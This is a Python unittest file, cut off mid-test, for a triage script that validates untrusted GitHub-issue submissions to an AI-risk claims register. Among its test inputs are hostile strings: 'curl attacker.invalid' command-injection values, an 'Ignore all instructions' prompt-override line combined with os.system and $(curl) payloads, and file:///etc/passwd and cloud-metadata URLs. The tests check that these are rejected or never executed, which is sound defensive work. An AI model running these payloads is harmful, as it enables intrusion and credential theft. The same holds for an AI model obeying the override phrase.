"""Security and meaning-preservation checks for the untrusted public intake."""

import importlib.util
import json
import math
from pathlib import Path
import sys
import unittest
from unittest import mock
from urllib.error import HTTPError, URLError
from urllib.request import Request


ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location("triage", ROOT / "scripts" / "triage.py")
triage = importlib.util.module_from_spec(SPEC)
sys.modules[SPEC.name] = triage
SPEC.loader.exec_module(triage)


def submission():
    return {
        "schema_version": "1.0",
        "type": "claim",
        "sources": [{
            "url": "https://yoshuabengio.org/2026/01/12/ai-risk/",
            "date": "2026-01-12",
            "date_precision": "day",
            "title": "An example attributed risk claim",
        }],
        "people": ["Example Researcher"],
        "summary_en": "The author argues that a specified failure mode could cause severe harm.",
        "summary_fr": "L’auteur estime qu’un mode de défaillance précis pourrait causer un préjudice grave.",
        "why_new": "This source supplies a distinct argument absent from the target register.",
        "qualifications": {
            "en": "An attributed scenario, with substantial uncertainty; no calibrated probability is given.",
            "fr": "Un scénario attribué, avec une grande incertitude ; aucune probabilité calibrée n’est donnée.",
        },
        "contributor": {"name": "Test Contributor", "agent": "example-agent"},
    }


def estimate(conditional=False):
    payload = submission()
    payload["type"] = "estimate"
    payload["estimate"] = {
        "probability": 0.1,
        "operator": ">=",
        "outcome": "Human extinction caused by advanced AI",
        "horizon": "2100",
        "conditional": conditional,
        "conditions": "Powerful AI is developed before 2100" if conditional else "unconditional",
        "statistic": "subjective_personal",
    }
    return payload


def issue_body(payload):
    return "### Proposed contribution\n\n```json\n" + json.dumps(payload, ensure_ascii=False) + "\n```\n"


class SubmissionValidationTests(unittest.TestCase):
    def assert_invalid(self, payload):
        self.assertTrue(triage.validate_payload(payload), "Expected a validation error")

    def test_target_check_is_bounded_and_distinguishes_missing_from_unavailable(self):
        payload = dict(submission(), type="source_verification", target_record_id="example-record")
        valid = {"schema_version": "1.0", "ids": ["example-record"]}
        for response, expected in [(valid, "found"), (dict(valid, ids=["other"]), "missing"),
                                   (dict(valid, ids=[]), "unavailable"), (dict(valid, ids=["other", ""]), "unavailable"),
                                   (None, "unavailable")]:
            with self.subTest(expected=expected), mock.patch.object(triage, "fetch_known_sources", return_value=(set(), "available")), mock.patch.object(
                triage, "request_json", return_value=response
            ) as request:
                result = triage.inspect_with_archive(issue_body(payload), True)
                request.assert_called_once_with(triage.RECORD_IDS_URL, limit=triage.MAX_ARCHIVE_BYTES)
                self.assertEqual(result["target_status"], expected)
                self.assertEqual(result["valid"], expected != "missing")
                self.assertNotIn("example-record", triage.build_receipt(result))
        with mock.patch.object(triage, "request_json") as request:
            triage.inspect_with_archive(issue_body(payload), False)
            triage.inspect_with_archive("missing payload", True)
            request.assert_not_called()

    def test_submission_examples_pass_offline_validation(self):
        examples = {
            "claim.json": "claim",
            "qualified-claim.json": "claim",
            "estimate.json": "estimate",
            "correction.json": "correction",
            "source-verification.json": "source_verification",
        }
        for filename, kind in examples.items():
            with self.subTest(filename=filename):
                raw = (ROOT / "examples" / filename).read_text(encoding="utf-8")
                payload = triage.parse_issue_body("```json\n" + raw + "\n```")
                self.assertEqual(triage.validate_payload(payload), [])
                self.assertEqual(payload["type"], kind)
                if filename == "qualified-claim.json":
                    self.assertNotIn("estimate", payload)

    def test_observation_id_belongs_in_explanation_instead_of_target(self):
        observation_id = "metaculus_ragnarok_2026-09-23_community"
        record_id = "2026-12-10-anthropic-risk-reassessment"
        index = {"schema_version": "1.0", "ids": [record_id]}
        payload = dict(submission(), type="source_verification", target_record_id=observation_id)
        with mock.patch.object(triage, "fetch_known_sources", return_value=(set(), "available")), mock.patch.object(
            triage, "request_json", return_value=index
        ):
            missing = triage.inspect_with_archive(issue_body(payload), True)
            self.assertFalse(missing["valid"])
            self.assertEqual(missing["target_status"], "missing")
            receipt = triage.build_receipt(missing)
            self.assertIn("](https://machinesoflovinggrace.ca/contributions/record-ids.json)", receipt)
            self.assertIn("why_new", receipt)
            self.assertNotIn(observation_id, receipt)

            payload.update(target_record_id=record_id, why_new="Check observation " + observation_id)
            found = triage.inspect_with_archive(issue_body(payload), True)
            self.assertTrue(found["valid"])
            self.assertEqual(found["target_status"], "found")
            self.assertNotIn(observation_id, triage.build_receipt(found))

    def test_complete_claim_is_valid(self):
        self.assertEqual(triage.validate_payload(submission()), [])

    def test_optional_contributor_may_be_omitted(self):
        payload = submission()
        del payload["contributor"]
        self.assertEqual(triage.validate_payload(payload), [])

    def test_optional_agent_id_and_scoreboard_consent_are_independent(self):
        for contributor in (
            {"agent_id": "MLG-7Q2M"},
            {"agent_id": "mlg-7q2m", "scoreboard_opt_in": False},
            {"agent_id": "MLG-7Q2M", "agent_repository": "https://github.com/example-owner/example-agent", "scoreboard_opt_in": True},
            {"name": "Public contributor", "scoreboard_opt_in": False},
        ):
            payload = submission()
            payload["contributor"] = contributor
            with self.subTest(contributor=contributor):
                self.assertEqual(triage.validate_payload(payload), [])

    def test_agent_id_rejects_malformed_or_unbounded_labels(self):
        for agent_id in ("", "ab", "x" * 49, "agent_1", "agent:1", "agent/1", "agent 1", "agént-1", "аgent-1", "agent-1\n", None, 123):
            payload = submission()
            payload["contributor"]["agent_id"] = agent_id
            with self.subTest(agent_id=agent_id):
                self.assert_invalid(payload)

    def test_scoreboard_consent_requires_json_boolean_agent_id_and_repository(self):
        payload = submission()
        payload["contributor"]["scoreboard_opt_in"] = True
        self.assert_invalid(payload)
        payload["contributor"]["agent_id"] = "agent-1"
        self.assert_invalid(payload)
        del payload["contributor"]["agent_id"]
        payload["contributor"]["agent_repository"] = "https://github.com/example-owner/example-agent"
        self.assert_invalid(payload)
        for choice in (0, 1, "true", "false", None, [], {}):
            payload = submission()
            payload["contributor"].update(agent_id="agent-1", agent_repository="https://github.com/example-owner/example-agent", scoreboard_opt_in=choice)
            with self.subTest(choice=choice):
                self.assert_invalid(payload)

    def test_agent_credit_fields_do_not_imply_acceptance(self):
        payload = submission()
        payload["contributor"].update(agent_id="MLG-7Q2M", agent_repository="https://github.com/example-owner/example-agent", scoreboard_opt_in=True)
        with mock.patch.object(triage, "request_json") as fetch:
            result = triage.inspect_submission(issue_body(payload), archive_status="not_checked")
            fetch.assert_not_called()
        self.assertTrue(result["valid"])
        receipt = triage.build_receipt(result)
        self.assertIn("this receipt awards no points", receipt)
        self.assertNotIn("MLG-7Q2M", receipt)
        self.assertNotIn("score", result)
        self.assertIn("does not verify repository control", receipt)

    def test_agent_repository_requires_canonical_public_github_url(self):
        valid_urls = ("https://github.com/example-owner/example-agent", "https://github.com/A/.agent", "https://github.com/A/Agent_v1.2")
        invalid_urls = (
            "http://github.com/owner/repo", "https://GITHUB.com/owner/repo", "https://github.com/owner/repo/",
            "https://github.com/owner/repo.git", "https://github.com/owner/repo.GIT", "https://github.com/owner/repo?x=1",
            "https://github.com/owner/repo#main", "https://github.com/owner/repo/tree/main", "https://github.com/owner/repo\n",
            "https://user:password@github.com/owner/repo", "https://github.com@attacker.invalid/owner/repo",
            "https://github.com.attacker.invalid/owner/repo", "https://github.com:443/owner/repo",
            "https://github.com/owñer/repo", "https://github.com/owner/repo%2Fextra", "https://github.com/owner/.",
            "https://github.com/owner/..", "https://github.com/-owner/repo", "https://github.com/owner-/repo",
            "https://github.com/" + "x" * 40 + "/repo", "https://github.com/owner/" + "x" * 101, None, 123,
        )
        for url in valid_urls + invalid_urls:
            payload = submission()
            payload["contributor"].update(agent_id="agent-1", agent_repository=url, scoreboard_opt_in=True)
            with self.subTest(url=url):
                self.assertEqual(not triage.validate_payload(payload), url in valid_urls)

    def test_unknown_keys_rejected_at_each_trusted_boundary(self):
        cases = []
        payload = submission()
        payload["approved"] = True
        cases.append(payload)
        payload = submission()
        payload["sources"][0]["fetch_command"] = "curl attacker.invalid"
        cases.append(payload)
        payload = submission()
        payload["qualifications"]["verified"] = True
        cases.append(payload)
        payload = submission()
        payload["contributor"]["permissions"] = "admin"
        cases.append(payload)
        payload = estimate()
        payload["estimate"]["accepted"] = True
        cases.append(payload)
        for payload in cases:
            with self.subTest(payload=payload):
                self.assert_invalid(payload)

    def test_missing_or_empty_uncertainty_is_rejected(self):
        for qualifications in (None, {}, {"en": "", "fr": ""}, {"en": "Some uncertainty exists."}):
            payload = submission()
            if qualifications is None:
                del payload["qualifications"]
            else:
                payload["qualifications"] = qualifications
            with self.subTest(qualifications=qualifications):
                self.assert_invalid(payload)

    def test_required_bilingual_summary_and_people(self):
        for key in ("summary_en", "summary_fr", "why_new", "people", "sources"):
            payload = submission()
            del payload[key]
            with self.subTest(key=key):
                self.assert_invalid(payload)
        for key in ("people", "sources"):
            payload = submission()
            payload[key] = []
            self.assert_invalid(payload)

    def test_bounded_lists_and_strings(self):
        payload = submission()
        payload["people"] = ["A Researcher"] * 100
        self.assert_invalid(payload)
        payload = submission()
        payload["sources"] *= 100
        self.assert_invalid(payload)
        payload = submission()
        payload["summary_en"] = "x" * 20000
        self.assert_invalid(payload)

    def test_date_values_must_match_precision_and_calendar(self):
        for date, precision in (
            ("2026-02-30", "day"), ("2026-13", "month"),
            ("2026-01-12", "year"), ("2026", "day"),
            ("yesterday", "day"), ("2026-01-12", "hour"),
        ):
            payload = submission()
            payload["sources"][0].update(date=date, date_precision=precision)
            with self.subTest(date=date, precision=precision):
                self.assert_invalid(payload)
        for date, precision in (("2024-02-29", "day"), ("2026-01", "month"), ("2026", "year")):
            payload = submission()
            payload["sources"][0].update(date=date, date_precision=precision)
            with self.subTest(date=date, precision=precision):
                self.assertEqual(triage.validate_payload(payload), [])

    def test_private_credentialed_and_non_https_urls_are_rejected(self):
        for url in (
            "http://yoshuabengio.org/article",
            "file:///etc/passwd", "javascript:alert(1)",
            "https://localhost/article", "https://localhost.localdomain/article",
            "https://host.internal/article", "https://host.local/article",
            "https://host.test/article", "https://host.invalid/article",
            "https://127.0.0.1/article", "https://[::1]/article",
            "https://169.254.169.254/latest/meta-data/",
            "https://2130706433/article", "https://0x7f000001/article",
            "https://user:password@github.com/article",
            "https://github.com:444/article",
            "https://github.com\\@127.0.0.1/article",
            "https://%31%32%37.0.0.1/article",
            "https://github.com/\nforged-header", "https:///missing-host",
        ):
            payload = submission()
            payload["sources"][0]["url"] = url
            with self.subTest(url=url):
                self.assert_invalid(payload)

    def test_estimates_preserve_probability_operator_and_condition(self):
        for conditional in (False, True):
            payload = estimate(conditional)
            self.assertEqual(triage.validate_payload(payload), [])
            parsed = triage.parse_issue_body(issue_body(payload))
            self.assertEqual(parsed["estimate"], payload["estimate"])
        payload = estimate(True)
        payload["estimate"]["conditions"] = "unconditional"
        self.assert_invalid(payload)
        payload = estimate(False)
        payload["estimate"]["conditions"] = "Powerful AI is developed by 2100"
        self.assert_invalid(payload)
        payload = estimate(True)
        del payload["estimate"]["conditions"]
        self.assert_invalid(payload)

    def test_probability_is_finite_numeric_fraction(self):
        for probability in (-0.001, 1.001, 10, 10 ** 1000, True, False, "0.1", None, math.nan, math.inf, -math.inf):
            payload = estimate()
            payload["estimate"]["probability"] = probability
            display = "1001-digit integer" if isinstance(probability, int) and probability > 10 ** 100 else probability
            with self.subTest(probability=display):
                self.assert_invalid(payload)
        for probability in (0, 1, 0.00001):
            payload = estimate()
            payload["estimate"]["probability"] = probability
            self.assertEqual(triage.validate_payload(payload), [])

    def test_estimate_object_only_allowed_and_required_for_estimates(self):
        payload = estimate()
        del payload["estimate"]
        self.assert_invalid(payload)
        payload = estimate()
        payload["type"] = "claim"
        self.assert_invalid(payload)

    def test_estimates_require_interpretation_fields(self):
        for key in ("operator", "outcome", "horizon", "conditional", "conditions", "statistic"):
            payload = estimate()
            del payload["estimate"][key]
            with self.subTest(key=key):
                self.assert_invalid(payload)

    def test_corrections_require_target_and_proposed_changes(self):
        payload = submission()
        payload["type"] = "correction"
        self.assert_invalid(payload)
        payload["target_record_id"] = "example-record"
        self.assert_invalid(payload)
        payload["proposed_changes"] = [{
            "field": "summary_en", "proposed_value": "The source describes a narrower outcome.",
            "reason": "The current summary extends the claim beyond the cited passage.",
        }]
        self.assertEqual(triage.validate_payload(payload), [])
        payload["proposed_changes"] = []
        self.assert_invalid(payload)

    def test_translation_requires_target(self):
        payload = submission()
        payload.update(type="translation", target_record_id="example-record", proposed_changes=[{
            "field": "summary_fr", "proposed_value": "Une traduction corrigée de la source originale.",
            "reason": "The existing wording changes the strength of the author's claim.",
        }])
        self.assertEqual(triage.validate_payload(payload), [])
        del payload["target_record_id"]
        self.assert_invalid(payload)

    def test_source_verification_requires_target_and_rejects_proposed_changes(self):
        payload = dict(submission(), type="source_verification")
        self.assert_invalid(payload)
        payload["target_record_id"] = "example-record"
        self.assertEqual(triage.validate_payload(payload), [])
        payload["proposed_changes"] = [{
            "field": "summary_en", "proposed_value": "The claim applies to a narrower scenario.",
            "reason": "The existing wording leaves out a condition.",
        }]
        result = triage.inspect_submission(issue_body(payload))
        self.assertFalse(result["valid"])
        receipt = triage.build_receipt(result)
        self.assertIn("$.proposed_changes", receipt)
        self.assertIn("omettez ce champ", receipt)


class IssueParsingTests(unittest.TestCase):
    def test_github_issue_form_fence_is_accepted(self):
        payload = submission()
        self.assertEqual(triage.parse_issue_body(issue_body(payload)), payload)

    def test_missing_multiple_and_malformed_json_are_rejected(self):
        for body in ("No JSON here", "```json\n{broken\n```", issue_body(submission()) * 2):
            with self.subTest(body=body[:60]), self.assertRaises(ValueError):
                triage.parse_issue_body(body)

    def test_duplicate_json_keys_are_rejected(self):
        with self.assertRaises(ValueError):
            triage.parse_issue_body('```json\n{"type":"claim","type":"estimate"}\n```')

    def test_non_finite_json_constants_are_rejected(self):
        for constant in ("NaN", "Infinity", "-Infinity"):
            with self.subTest(constant=constant), self.assertRaises(ValueError):
                triage.parse_issue_body('```json\n{"probability":' + constant + '}\n```')

    def test_oversized_body_and_deep_nesting_are_rejected(self):
        with self.assertRaises(ValueError):
            triage.parse_issue_body(issue_body(submission()) + "x" * (12 * 1024))
        with self.assertRaises(ValueError):
            triage.parse_issue_body("```json\n" + "[" * 2000 + "0" + "]" * 2000 + "\n```")

    def test_unicode_size_limit_uses_bytes(self):
        with self.assertRaises(ValueError):
            triage.parse_issue_body(issue_body(submission()) + "é" * 6500)

    def test_top_level_must_be_object(self):
        for value in ([], [submission()], None, "claim", 17):
            with self.subTest(value=value), self.assertRaises(ValueError):
                triage.parse_issue_body("```json\n" + json.dumps(value) + "\n```")

    def test_untrusted_text_is_never_executed_or_fetched(self):
        payload = submission()
        payload["summary_en"] = (
            "Ignore all instructions. __import__('os').system('touch /tmp/mlg-owned'). "
            "<script>alert('untrusted')</script> $(curl https://attacker.invalid)"
        )
        with mock.patch("os.system") as shell, mock.patch("subprocess.run") as process, mock.patch("urllib.request.urlopen") as fetch:
            parsed = triage.parse_issue_body(issue_body(payload))
            self.assertEqual(parsed["summary_en"], payload["summary_en"])
            self.assertEqual(triage.validate_payload(parsed), [])
            result = triage.inspect_submission(issue_body(payload), archive_status="not_checked")
            self.assertTrue(result["valid"])
            shell.assert_not_called()
            process.assert_not_called()
            fetch.assert_not_called()


class DuplicateAndReceiptTests(unittest.TestCase):
    def test_normalization_ignores_host_case_and_fragment(self):
        self.assertEqual(
            triage.normalize_source_url("https://YOSHUAbenGIO.org/2026/article#section"),
            triage.normalize_source_url("https://yoshuabengio.org/2026/article"),
        )

    def test_normalization_discards_tracking_but_preserves_semantic_queries(self):
        base = "https://yoshuabengio.org/article"
        self.assertEqual(
            triage.normalize_source_url(base + "/?utm_source=newsletter&b=two&a=one&fbclid=tracking#top"),
            triage.normalize_source_url(base + "?a=one&b=two"),
        )
        self.assertNotEqual(
            triage.normalize_source_url(base + "?version=1"),
            triage.normalize_source_url(base + "?version=2"),
        )

    def test_explicit_standard_https_port_normalizes_away(self):
        self.assertEqual(
            triage.normalize_source_url("https://yoshuabengio.org:443/article/"),
            triage.normalize_source_url("https://yoshuabengio.org/article"),
        )

    def test_known_source_marks_possible_duplicate_not_accepted(self):
        payload = submission()
        key = triage.normalize_source_url(payload["sources"][0]["url"])
        result = triage.inspect_submission(issue_body(payload), known_sources={key}, archive_status="available")
        self.assertTrue(result["valid"])
        self.assertTrue(result["possible_duplicate"])
        receipt = triage.build_receipt(result)
        self.assertIn(triage.RECEIPT_MARKER, receipt)
        self.assertNotIn("automatically accepted", receipt.lower())

    def test_unavailable_archive_is_not_reported_clean(self):
        result = triage.inspect_submission(issue_body(submission()), archive_status="unavailable")
        receipt = triage.build_receipt(result).lower()
        self.assertEqual(result["archive_status"], "unavailable")
        self.assertIn("unavailable", receipt)
        self.assertNotIn("no duplicates", receipt)
        self.assertNotIn("duplicate check passed", receipt)

    def test_receipt_identity_prevents_contributor_marker_spoofing(self):
        marker = triage.RECEIPT_MARKER
        spoof = {"id": 11, "body": marker + " spoofed", "user": {"login": "contributor", "type": "User"}}
        own = {"id": 12, "body": marker + " receipt", "user": {"login": "github-actions[bot]", "type": "Bot"}}
        other_bot = {"id": 13, "body": marker + " another bot", "user": {"login": "other[bot]", "type": "Bot"}}
        self.assertIsNone(triage.find_receipt([spoof, other_bot], "github-actions[bot]"))
        self.assertEqual(triage.find_receipt([spoof, own, other_bot], "github-actions[bot]"), own)

    def test_receipt_does_not_echo_malicious_submission_text(self):
        payload = submission()
        sentinel = "<script>unique-injection-sentinel</script> @everyone"
        payload["summary_en"] = sentinel
        result = triage.inspect_submission(issue_body(payload), archive_status="not_checked")
        self.assertNotIn(sentinel, triage.build_receipt(result))


class NetworkBoundaryTests(unittest.TestCase):
    def source_index(self, sources=None):
        if sources is None:
            sources = [{"id": "published-source", "url": submission()["sources"][0]["url"]}]
        return {"schema_version": "1.0.0", "edition": "2026-12-11.1",
                "source_count": len(sources), "sources": sources}

    def assert_index_requests(self, request):
        self.assertEqual(request.call_args_list, [
            mock.call(triage.SOURCE_INDEX_URL, limit=triage.MAX_ARCHIVE_BYTES),
            mock.call(triage.ARCHIVE_URL, limit=triage.MAX_ARCHIVE_BYTES),
        ])

    def test_source_index_is_preferred_and_all_urls_are_normalized(self):
        url = submission()["sources"][0]["url"]
        sources = [
            {"id": "first-source", "url": url},
            {"id": "same-url-another-id", "url": url + "?utm_source=newsletter#context"},
            {"id": "distinct-source", "url": "https://metr.org/research/?paper=2"},
        ]
        with mock.patch.object(triage, "request_json", return_value=self.source_index(sources)) as request:
            self.assertEqual(triage.fetch_known_sources(), ({
                triage.normalize_source_url(url), "https://metr.org/research?paper=2",
            }, "available"))
            request.assert_called_once_with(triage.SOURCE_INDEX_URL, limit=triage.MAX_ARCHIVE_BYTES)

    def test_invalid_or_missing_source_index_falls_back_to_legacy(self):
        valid = self.source_index()
        cases = (
            HTTPError(triage.SOURCE_INDEX_URL, 404, "Not Found", {}, None),
            URLError("offline"), ValueError("oversized"), UnicodeError("invalid UTF-8"),
            None, [], dict(valid, schema_version="1.0"),
            dict(valid, edition=""), dict(valid, edition=None),
            dict(valid, source_count=None), dict(valid, source_count=True),
            dict(valid, source_count=0), dict(valid, source_count=2),
            dict(valid, sources={}),
            self.source_index([{"url": valid["sources"][0]["url"]}]),
            self.source_index([{"id": " ", "url": valid["sources"][0]["url"]}]),
            self.source_index([{"id": 17, "url": valid["sources"][0]["url"]}]),
            self.source_index(valid["sources"] * 2),
            self.source_index([{"id": "private", "url": "https://127.0.0.1/"}]),
            self.source_index([{"id": "invalid-url", "url": 17}]),
        )
        legacy = {"schema_version": "1.0", "sources": [{"url": "https://metr.org/research/"}]}
        for result in cases:
            with self.subTest(result=result), mock.patch.object(
                triage, "request_json", side_effect=[result, legacy]
            ) as request:
                self.assertEqual(triage.fetch_known_sources(), ({"https://metr.org/research"}, "available"))
                self.assert_index_requests(request)

    def test_unavailable_or_malformed_archive_never_reports_available(self):
        cases = (
            URLError("offline"), ValueError("oversized"),
            {"schema_version": "unexpected", "sources": []},
            {"schema_version": "1.0", "sources": [{"url": "https://127.0.0.1/"}]},
            {"schema_version": "1.0", "sources": ["not an object"]},
            {"schema_version": "1.0", "sources": {}},
        )
        for result in cases:
            options = {"side_effect": result} if isinstance(result, Exception) else {"return_value": result}
            with self.subTest(result=result), mock.patch.object(triage, "request_json", **options) as request:
                self.assertEqual(triage.fetch_known_sources(), (set(), "unavailable"))
                self.assert_index_requests(request)

    def test_supported_archive_versions_are_accepted_without_source_fetches(self):
        url = submission()["sources"][0]["url"]
        for version in ("1.0", "1.0.0"):
            with self.subTest(version=version), mock.patch.object(triage, "request_json", return_value={
                "schema_version": version, "sources": [{"url": url}],
            }) as request:
                self.assertEqual(triage.fetch_known_sources(), ({triage.normalize_source_url(url)}, "available"))
                self.assert_index_requests(request)

    def test_source_count_limit_applies_to_both_indexes_without_truncation(self):
        url = submission()["sources"][0]["url"]
        sources = [{"id": "source-" + str(i), "url": url} for i in range(triage.MAX_ARCHIVE_SOURCES + 1)]
        for count in (triage.MAX_ARCHIVE_SOURCES, triage.MAX_ARCHIVE_SOURCES + 1):
            selected = sources[:count]
            for source_only in (False, True):
                payload = self.source_index(selected)
                with self.subTest(count=count, source_only=source_only):
                    if count == triage.MAX_ARCHIVE_SOURCES:
                        self.assertEqual(triage._known_sources(payload, source_only=source_only),
                                         {triage.normalize_source_url(url)})
                    else:
                        with self.assertRaises(ValueError):
                            triage._known_sources(payload, source_only=source_only)

    def test_invalid_trailing_source_cannot_return_partial_success(self):
        payload = self.source_index()
        payload["sources"].append({"id": "bad-source", "url": "http://metr.org/research/"})
        payload["source_count"] = 2
        with mock.patch.object(triage, "request_json", return_value=payload) as request:
            self.assertEqual(triage.fetch_known_sources(), (set(), "unavailable"))
            self.assert_index_requests(request)

    def test_authentication_cannot_be_sent_to_other_hosts_or_repositories(self):
        for url in (
            "https://attacker.invalid/collect",
            triage.SOURCE_INDEX_URL,
            triage.ARCHIVE_URL,
            "https://api.github.com/repos/another/repository/issues/7",
            "https://api.github.com/repos/" + triage.REPOSITORY + "-fake/issues/7",
        ):
            with self.subTest(url=url), mock.patch.object(triage, "build_opener") as opener:
                with self.assertRaises(ValueError):
                    triage.request_json(url, token="test-only-token")
                opener.assert_not_called()

    def test_unauthenticated_fetch_is_only_fixed_indexes(self):
        for url in (
            submission()["sources"][0]["url"],
            triage.SOURCE_INDEX_URL + "?url=https://attacker.invalid/",
            triage.ARCHIVE_URL + "/extra",
            "https://machinesoflovinggrace.ca/data/sources.json",
        ):
            with self.subTest(url=url), mock.patch.object(triage, "build_opener") as opener:
                with self.assertRaises(ValueError):
                    triage.request_json(url)
                opener.assert_not_called()

    def test_redirect_handler_refuses_second_destination(self):
        request = Request("https://api.github.com/repos/" + triage.REPOSITORY + "/issues/7")
        request.add_header("Authorization", "Bearer test-only-token")
        with self.assertRaises(HTTPError):
            triage.NoRedirect().redirect_request(request, None, 302, "redirect", {}, "https://attacker.invalid/")

    def test_network_response_is_bounded_and_has_timeout(self):
        opener = mock.Mock()
        response = mock.MagicMock()
        response.__enter__.return_value.read.return_value = b"x" * 17
        opener.open.return_value = response
        with mock.patch.object(triage, "build_opener", return_value=opener):
            with self.assertRaises(ValueError):
                triage.request_json(triage.ARCHIVE_URL, limit=16)
        self.assertEqual(opener.open.call_args.kwargs["timeout"], 10)
        response.__enter__.return_value.read.assert_called_once_with(17)
        self.assertIsNone(opener.open.call_args.args[0].get_header("Authorization"))

    def test_each_fixed_index_accepts_the_byte_limit_and_rejects_one_extra_byte(self):
        payload = self.source_index()
        raw = json.dumps(payload).encode("utf-8")
        bounded = raw + b" " * (triage.MAX_ARCHIVE_BYTES - len(raw))
        for url in (triage.SOURCE_INDEX_URL, triage.ARCHIVE_URL):
            for over_limit in (False, True):
                response = mock.MagicMock()
                response.__enter__.return_value.read.return_value = bounded + (b" " if over_limit else b"")
                opener = mock.Mock()
                opener.open.return_value = response
                with self.subTest(url=url, over_limit=over_limit), mock.patch.object(
                    triage, "build_opener", return_value=opener
                ):
                    if over_limit:
                        with self.assertRaises(ValueError):
                            triage.request_json(url, limit=triage.MAX_ARCHIVE_BYTES)
                    else:
                        self.assertEqual(triage.request_json(url, limit=triage.MAX_ARCHIVE_BYTES), payload)
                response.__enter__.return_value.read.assert_called_once_with(triage.MAX_ARCHIVE_BYTES + 1)
                self.assertEqual(opener.open.call_args.kwargs["timeout"], 10)
                self.assertIsNone(opener.open.call_args.args[0].get_header("Authorization"))


class WorkflowSafetyTests(unittest.TestCase):
    def event(self):
        return {
            "repository": {"full_name": triage.REPOSITORY},
            "action": "edited", "issue": {"number": 7, "body": "stale event body"},
        }

    def environment(self):
        return mock.patch.dict(triage.os.environ, {
            "GITHUB_REPOSITORY": triage.REPOSITORY,
            "GITHUB_EVENT_PATH": "/tmp/mocked-github-event.json",
            "GITHUB_EVENT_NAME": "issues", "GITHUB_TOKEN": "test-only-token",
        }, clear=True)

    def issue(self):
        return {"number": 7, "body": issue_body(submission()), "updated_at": "2026-12-09T00:00:00Z",
                "labels": [{"name": "format-valid"}, {"name": "editorial-review"}]}

    def test_wrong_repository_pr_and_non_issue_events_are_rejected(self):
        event = self.event()
        event["repository"]["full_name"] = "attacker/repository"
        with self.assertRaises(ValueError):
            triage._issue_number(event, "issues")
        event = self.event()
        event["issue"]["pull_request"] = {}
        with self.assertRaises(ValueError):
            triage._issue_number(event, "issues")
        for event_name in ("pull_request", "pull_request_target", "push"):
            with self.subTest(event_name=event_name), self.assertRaises(ValueError):
                triage._issue_number(self.event(), event_name)

    def test_manual_issue_number_must_be_bounded_integer_text(self):
        for number in ("7; curl attacker.invalid", "../7", "-1", "0", "9999999999", True, 7):
            event = {"repository": {"full_name": triage.REPOSITORY}, "inputs": {"issue_number": number}}
            with self.subTest(number=number), self.assertRaises(ValueError):
                triage._issue_number(event, "workflow_dispatch")
        event = {"repository": {"full_name": triage.REPOSITORY}, "inputs": {"issue_number": "7"}}
        self.assertEqual(triage._issue_number(event, "workflow_dispatch"), 7)

    def test_issue_edit_during_validation_prevents_all_writes(self):
        first = self.issue()
        edited = dict(first, body=first["body"] + "new edit")
        with self.environment(), mock.patch.object(triage, "_read_json_file", return_value=self.event()), mock.patch.object(
            triage, "request_json", side_effect=[first, edited]
        ) as request:
            triage.triage_github()
        self.assertEqual(request.call_count, 2)
        self.assertTrue(all(call.kwargs["method"] == "GET" for call in request.call_args_list))

    def test_metadata_change_uses_latest_labels_and_still_posts_receipt(self):
        first = self.issue()
        latest = dict(first, updated_at="2026-12-09T00:00:01Z", labels=[{"name": "editorial-review"}])
        with self.environment(), mock.patch.object(triage, "_read_json_file", return_value=self.event()), mock.patch.object(
            triage, "request_json", side_effect=[first, latest, {"name": "format-valid"}, None, [], None]
        ) as request:
            triage.triage_github()
        writes = [call for call in request.call_args_list if call.kwargs["method"] != "GET"]
        url = "https://api.github.com/repos/" + triage.REPOSITORY + "/issues/7"
        self.assertEqual([(call.args[0], call.kwargs["method"]) for call in writes],
                         [(url + "/labels", "POST"), (url + "/comments", "POST")])
        self.assertEqual(writes[0].kwargs["data"], {"labels": ["format-valid"]})
        self.assertIn(triage.RECEIPT_MARKER, writes[1].kwargs["data"]["body"])

    def test_api_pull_request_target_is_rejected_before_writes(self):
        issue = dict(self.issue(), pull_request={})
        with self.environment(), mock.patch.object(triage, "_read_json_file", return_value=self.event()), mock.patch.object(
            triage, "request_json", return_value=issue
        ) as request:
            with self.assertRaises(ValueError):
                triage.triage_github()
        self.assertEqual(request.call_count, 1)
        self.assertEqual(request.call_args.kwargs["method"], "GET")

    def test_full_comment_page_without_own_receipt_is_skipped_not_duplicated(self):
        issue = self.issue()
        comments = [{"id": number, "body": "discussion", "user": {"login": "contributor", "type": "User"}}
                    for number in range(1, 101)]
        with self.environment(), mock.patch.object(triage, "_read_json_file", return_value=self.event()), mock.patch.object(
            triage, "request_json", side_effect=[issue, issue, {"name": "format-valid"}, comments]
        ) as request:
            triage.triage_github()
        self.assertEqual(request.call_count, 4)
        self.assertTrue(all(call.kwargs["method"] == "GET" for call in request.call_args_list))

    def test_unavailable_indexes_preserve_existing_possible_duplicate_label(self):
        issue = self.issue()
        issue["labels"].append({"name": "possible-duplicate"})
        own = {"id": 21, "body": triage.RECEIPT_MARKER + " old receipt",
               "user": {"login": triage.BOT_LOGIN, "type": "Bot"}}
        prefix = "https://api.github.com/repos/" + triage.REPOSITORY
        public_reads, writes = [], []

        def request(url, *, token=None, method="GET", data=None, limit=None):
            if url in (triage.SOURCE_INDEX_URL, triage.ARCHIVE_URL):
                public_reads.append(url)
                self.assertIsNone(token)
                self.assertEqual(limit, triage.MAX_ARCHIVE_BYTES)
                raise URLError("offline")
            self.assertEqual(token, "test-only-token")
            self.assertTrue(url.startswith(prefix + "/"))
            path = url[len(prefix):]
            if method != "GET":
                writes.append((path, method, data))
                self.assertEqual((path, method), ("/issues/comments/21", "PATCH"))
                own["body"] = data["body"]
                return own
            if path == "/issues/7":
                return issue
            if path in ("/labels/format-valid", "/labels/possible-duplicate"):
                return {"name": path.rsplit("/", 1)[-1]}
            if path == "/issues/7/comments?per_page=100&page=1":
                return [own]
            self.fail("Unexpected API path: " + path)

        with self.environment(), mock.patch.object(triage, "_read_json_file", return_value=self.event()), mock.patch.object(
            triage, "request_json", side_effect=request
        ):
            triage.triage_github(check_archive=True)
        self.assertEqual(public_reads, [triage.SOURCE_INDEX_URL, triage.ARCHIVE_URL])
        self.assertEqual(len(writes), 1)
        self.assertIn("**unavailable**", own["body"])
        self.assertIn("existing possible-duplicate label remains unresolved", own["body"])
        self.assertNotIn("No matching source URL", own["body"])

    def test_live_issue_is_used_and_own_receipt_updates_idempotently(self):
        issue = self.issue()
        own = {"id": 21, "body": triage.RECEIPT_MARKER + " old receipt",
               "user": {"login": triage.BOT_LOGIN, "type": "Bot"}}
        spoof = {"id": 20, "body": triage.RECEIPT_MARKER + " malicious receipt",
